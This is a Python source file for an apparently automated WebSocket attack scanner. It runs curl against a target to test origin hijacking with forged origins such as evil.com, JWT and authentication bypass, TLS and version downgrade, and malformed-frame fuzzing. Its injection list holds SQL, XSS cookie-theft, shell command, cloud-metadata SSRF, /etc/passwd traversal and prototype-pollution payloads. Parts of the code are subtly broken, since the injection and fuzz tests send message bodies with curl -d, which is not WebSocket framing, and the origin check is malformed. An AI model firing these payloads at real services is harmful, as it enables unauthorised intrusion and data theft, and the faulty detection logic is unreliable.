"""
WebSocket Security Tool — CSWSH, message injection, origin bypass, fuzzing.

Capabilities:
  - Cross-Site WebSocket Hijacking (CSWSH) testing
  - Message injection and manipulation
  - Origin header bypass testing
  - Authentication token testing
  - Protocol downgrade attacks
  - Frame fuzzing (text, binary, control frames)
  - Connection flood testing
"""
import asyncio
import json
import logging
import re
import time
from dataclasses import dataclass, field
from typing import Any, Optional

from agenticscanner.tools.base import BaseTool, ToolResult

logger = logging.getLogger(__name__)


@dataclass
class WebSocketMessage:
    """A captured WebSocket message."""
    direction: str  # "sent" or "received"
    data: str
    timestamp: float = field(default_factory=time.time)
    frame_type: str = "text"


class WebSocketTool(BaseTool):
    """WebSocket security testing tool."""

    name = "websocket_tool"
    description = "WebSocket endpoint security testing"
    binary_name = "curl"

    def __init__(self):
        super().__init__()
        self._messages: list[WebSocketMessage] = []

    def test_cswsh(self, ws_url: str, origins: Optional[list[str]] = None,
                   headers: Optional[dict] = None) -> ToolResult:
        """
        Test for Cross-Site WebSocket Hijacking (CSWSH).
        Checks if WebSocket endpoint validates Origin header.
        
        Args:
            ws_url: WebSocket URL (ws:// or wss://)
            origins: List of evil origins to test
            headers: Additional headers (cookies, auth tokens)
        """
        if not origins:
            # Extract base domain for crafting evil origins
            import urllib.parse
            parsed = urllib.parse.urlparse(ws_url)
            base_domain = parsed.hostname or "target.com"
            origins = [
                "https://evil.com",
                f"https://evil-{base_domain}",
                f"https://{base_domain}.evil.com",
                "null",
                "",
                f"https://sub.{base_domain}",
                "https://localhost",
            ]

        results = {"vulnerable": False, "accepted_origins": []}

        # Convert ws:// to http:// for the upgrade request
        http_url = ws_url.replace("ws://", "http://").replace("wss://", "https://")

        for origin in origins:
            cmd = [
                "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                "-H", "Upgrade: websocket",
                "-H", "Connection: Upgrade",
                "-H", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==",
                "-H", "Sec-WebSocket-Version: 13",
                "-H", f"Origin: {origin}",
            ]

            if headers:
                for k, v in headers.items():
                    cmd.extend(["-H", f"{k}: {v}"])

            cmd.append(http_url)

            result = self._run_command(cmd, timeout=15)
            status = result.stdout.strip()

            if status == "101":
                results["accepted_origins"].append(origin)
                if origin not in ("", f"https://{ws_url.split('//')[1].split('/')[0]}\
".split(':')[0]):
                    results["vulnerable"] = True

        return ToolResult(
            tool_name=self.name,
            command=f"cswsh_test {ws_url}",
            stdout=json.dumps(results, indent=2),
            stderr="",
            return_code=0,
            execution_time=0,
            success=True,
            parsed_data=results,
        )

    def test_auth_bypass(self, ws_url: str,
                         auth_headers: Optional[dict] = None) -> ToolResult:
        """
        Test if WebSocket endpoint requires proper authentication.
        Attempts connection without auth, with expired tokens, etc.
        """
        http_url = ws_url.replace("ws://", "http://").replace("wss://", "https://")
        results = {"tests": []}

        test_cases = [
            ("no_auth", {}),
            ("empty_token", {"Authorization": "Bearer "}),
            ("invalid_token", {"Authorization": "Bearer invalidtoken123"}),
            ("expired_jwt", {"Authorization": "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwiZXhwIjoxfQ.invalid"}),
            ("none_algo_jwt", {"Authorization": "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIn0."}),
        ]

        for test_name, test_headers in test_cases:
            cmd = [
                "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                "-H", "Upgrade: websocket",
                "-H", "Connection: Upgrade",
                "-H", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==",
                "-H", "Sec-WebSocket-Version: 13",
            ]
            for k, v in test_headers.items():
                cmd.extend(["-H", f"{k}: {v}"])
            cmd.append(http_url)

            result = self._run_command(cmd, timeout=10)
            status = result.stdout.strip()

            results["tests"].append({
                "name": test_name,
                "status_code": status,
                "connected": status == "101",
            })

        # Check if any bypass worked
        results["auth_bypass_possible"] = any(
            t["connected"] for t in results["tests"]
            if t["name"] not in ("with_valid_auth",)
        )

        return ToolResult(
            tool_name=self.name,
            command=f"ws_auth_bypass {ws_url}",
            stdout=json.dumps(results, indent=2),
            stderr="",
            return_code=0,
            execution_time=0,
            success=True,
            parsed_data=results,
        )

    def test_message_injection(self, ws_url: str,
                               headers: Optional[dict] = None) -> ToolResult:
        """
        Test message injection vulnerabilities via WebSocket.
        Sends various payloads to test for injection flaws.
        """
        results = {"payloads_tested": 0, "potential_vulns": []}

        injection_payloads = [
            # SQLi via WebSocket
            {"type": "sqli", "data": '{"query": "1\' OR 1=1 -- -"}'},
            {"type": "sqli", "data": '{"id": "1 UNION SELECT username,password FROM users -- -"}'},
            # XSS via WebSocket
            {"type": "xss", "data": '{"message": "<script>alert(document.cookie)</script>"}'},
            {"type": "xss", "data": '{"name": "<img src=x onerror=alert(1)>"}'},
            # Command injection
            {"type": "cmdi", "data": '{"cmd": "test; id"}'},
            {"type": "cmdi", "data": '{"file": "test$(id)"}'},
            # SSRF
            {"type": "ssrf", "data": '{"url": "http://169.254.169.254/latest/meta-data/"}'},
            # Path traversal
            {"type": "lfi", "data": '{"file": "../../../../etc/passwd"}'},
            # NoSQL injection
            {"type": "nosql", "data": '{"username": {"$gt": ""}, "password": {"$gt": ""}}'},
            # LDAP injection
            {"type": "ldap", "data": '{"user": "*)(&"}'},
            # JSON injection / prototype pollution
            {"type": "proto_pollution", "data": '{"__proto__": {"isAdmin": true}}'},
            {"type": "proto_pollution", "data": '{"constructor": {"prototype": {"isAdmin": true}}}'},
        ]

        # Use websocat or curl for each payload
        http_url = ws_url.replace("ws://", "http://").replace("wss://", "https://")

        for payload in injection_payloads:
            results["payloads_tested"] += 1

            # Build command to send WS message
            cmd = [
                "curl", "-s", "-N",
                "--max-time", "5",
                "-H", "Upgrade: websocket",
                "-H", "Connection: Upgrade",
                "-H", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==",
                "-H", "Sec-WebSocket-Version: 13",
                "-d", payload["data"],
            ]
            if headers:
                for k, v in headers.items():
                    cmd.extend(["-H", f"{k}: {v}"])
            cmd.append(http_url)

            result = self._run_command(cmd, timeout=10)

            # Analyze response for vulnerability indicators
            response = result.stdout.lower()
            vuln_indicators = {
                "sqli": ["sql", "syntax", "mysql", "postgresql", "sqlite", "error in your"],
                "xss": ["<script>", "onerror", "alert("],
                "cmdi": ["uid=", "root:", "www-data"],
                "ssrf": ["ami-", "instance-id", "meta-data"],
                "lfi": ["root:x:", "daemon:x:", "/bin/bash"],
                "nosql": ["mongodb", "operator"],
                "proto_pollution": ["isadmin", "true"],
            }

            indicators = vuln_indicators.get(payload["type"], [])
            for indicator in indicators:
                if indicator in response:
                    results["potential_vulns"].append({
                        "type": payload["type"],
                        "payload": payload["data"][:200],
                        "indicator": indicator,
                    })
                    break

        return ToolResult(
            tool_name=self.name,
            command=f"ws_injection_test {ws_url}",
            stdout=json.dumps(results, indent=2),
            stderr="",
            return_code=0,
            execution_time=0,
            success=True,
            parsed_data=results,
        )

    def test_protocol_downgrade(self, ws_url: str,
                                headers: Optional[dict] = None) -> ToolResult:
        """
        Test WebSocket protocol downgrade vulnerabilities.
        Try to force WS instead of WSS, or older protocol versions.
        """
        results = {"tests": []}

        # Test 1: Force ws:// if target uses wss://
        if ws_url.startswith("wss://"):
            downgraded_url = ws_url.replace("wss://", "ws://")
            http_url = downgraded_url.replace("ws://", "http://")
            cmd = [
                "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                "-H", "Upgrade: websocket",
                "-H", "Connection: Upgrade",
                "-H", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==",
                "-H", "Sec-WebSocket-Version: 13",
                http_url,
            ]
            result = self._run_command(cmd, timeout=10)
            results["tests"].append({
                "name": "tls_downgrade",
                "status": result.stdout.strip(),
                "vulnerable": result.stdout.strip() == "101",
            })

        # Test 2: Older WebSocket versions
        for version in ["7", "8", "0"]:
            http_url = ws_url.replace("ws://", "http://").replace("wss://", "https://")
            cmd = [
                "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                "-H", "Upgrade: websocket",
                "-H", "Connection: Upgrade",
                "-H", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==",
                "-H", f"Sec-WebSocket-Version: {version}",
                http_url,
            ]
            if headers:
                for k, v in headers.items():
                    cmd.extend(["-H", f"{k}: {v}"])
            result = self._run_command(cmd, timeout=10)
            results["tests"].append({
                "name": f"version_{version}",
                "status": result.stdout.strip(),
                "accepted": result.stdout.strip() == "101",
            })

        results["vulnerable"] = any(t.get("vulnerable") or t.get("accepted") for t in results["tests"])

        return ToolResult(
            tool_name=self.name,
            command=f"ws_protocol_downgrade {ws_url}",
            stdout=json.dumps(results, indent=2),
            stderr="",
            return_code=0,
            execution_time=0,
            success=True,
            parsed_data=results,
        )

    def fuzz_frames(self, ws_url: str, headers: Optional[dict] = None) -> ToolResult:
        """
        Fuzz WebSocket frames with malformed data.
        Tests for buffer overflow, format string, and parser vulnerabilities.
        """
        fuzz_payloads = [
            # Oversized messages
            "A" * 65536,
            "A" * 1048576,
            # Null bytes
            "\x00" * 100,
            "test\x00admin",
            # Format strings
            "%s" * 100,
            "%x" * 100,
            "%n" * 10,
            # Unicode edge cases
            "\uffff" * 100,
            "\ud800",  # Lone surrogate
            # Control characters
            "\x01\x02\x03\x04\x05",
            # JSON bombs
            '{"a":' * 100 + '"b"' + '}' * 100,
            # Large numbers
            '{"value": ' + '9' * 1000 + '}',
            # Deeply nested arrays
            '[' * 100 + '1' + ']' * 100,
        ]

        results = {"payloads_tested": len(fuzz_payloads), "crashes": [], "errors": []}

        http_url = ws_url.replace("ws://", "http://").replace("wss://", "https://")

        for i, payload in enumerate(fuzz_payloads):
            cmd = [
                "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                "--max-time", "5",
                "-H", "Upgrade: websocket",
                "-H", "Connection: Upgrade",
                "-H", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==",
                "-H", "Sec-WebSocket-Version: 13",
                "-d", payload[:10000],  # Limit payload size for curl
            ]
            if headers:
                for k, v in headers.items():
                    cmd.extend(["-H", f"{k}: {v}"])
            cmd.append(http_url)

            result = self._run_command(cmd, timeout=10)
            status = result.stdout.strip()

            if status in ("500", "502", "503"):
                results["crashes"].append({
                    "index": i,
                    "payload_preview": payload[:100],
                    "status": status,
                })
            elif result.return_code != 0:
                results["errors"].append({
                    "index": i,
                    "error": result.stderr[:200],
                })

        results["potential_vuln"] = len(results["crashes"]) > 0

        return ToolResult(
            tool_name=self.name,
            command=f"ws_fuzz {ws_url}",
            stdout=json.dumps(results, indent=2),
            stderr="",
            return_code=0,
            execution_time=0,
            success=True,
            parsed_data=results,
        )

    def full_scan(self, ws_url: str, headers: Optional[dict] = None) -> ToolResult:
        """Run all WebSocket security tests."""
        all_results = {}

        tests = [
            ("cswsh", lambda: self.test_cswsh(ws_url, headers=headers)),
            ("auth_bypass", lambda: self.test_auth_bypass(ws_url, headers=headers)),
            ("message_injection", lambda: self.test_message_injection(ws_url, headers=headers)),
            ("protocol_downgrade", lambda: self.test_protocol_downgrade(ws_url, headers=headers)),
            ("fuzz", lambda: self.fuzz_frames(ws_url, headers=headers)),
        ]

        for name, test_fn in tests:
            try:
                result = test_fn()
                all_results[name] = result.parsed_data or {}
            except Exception as e:
                all_results[name] = {"error": str(e)}

        vulnerabilities = []
        if all_results.get("cswsh", {}).get("vulnerable"):
            vulnerabilities.append("CSWSH")
        if all_results.get("auth_bypass", {}).get("auth_bypass_possible"):
            vulnerabilities.append("Auth Bypass")
        if all_results.get("message_injection", {}).get("potential_vulns"):
            vulnerabilities.append("Message Injection")
        if all_results.get("protocol_downgrade", {}).get("vulnerable"):
            vulnerabilities.append("Protocol Downgrade")
        if all_results.get("fuzz", {}).get("potential_vuln"):
            vulnerabilities.append("Frame Parsing")

        all_results["summary"] = {
            "total_tests": len(tests),
            "vulnerabilities_found": vulnerabilities,
            "vuln_count": len(vulnerabilities),
        }

        return ToolResult(
            tool_name=self.name,
            command=f"ws_full_scan {ws_url}",
            stdout=json.dumps(all_results, indent=2),
            stderr="",
            return_code=0,
            execution_time=0,
            success=True,
            parsed_data=all_results,
        )
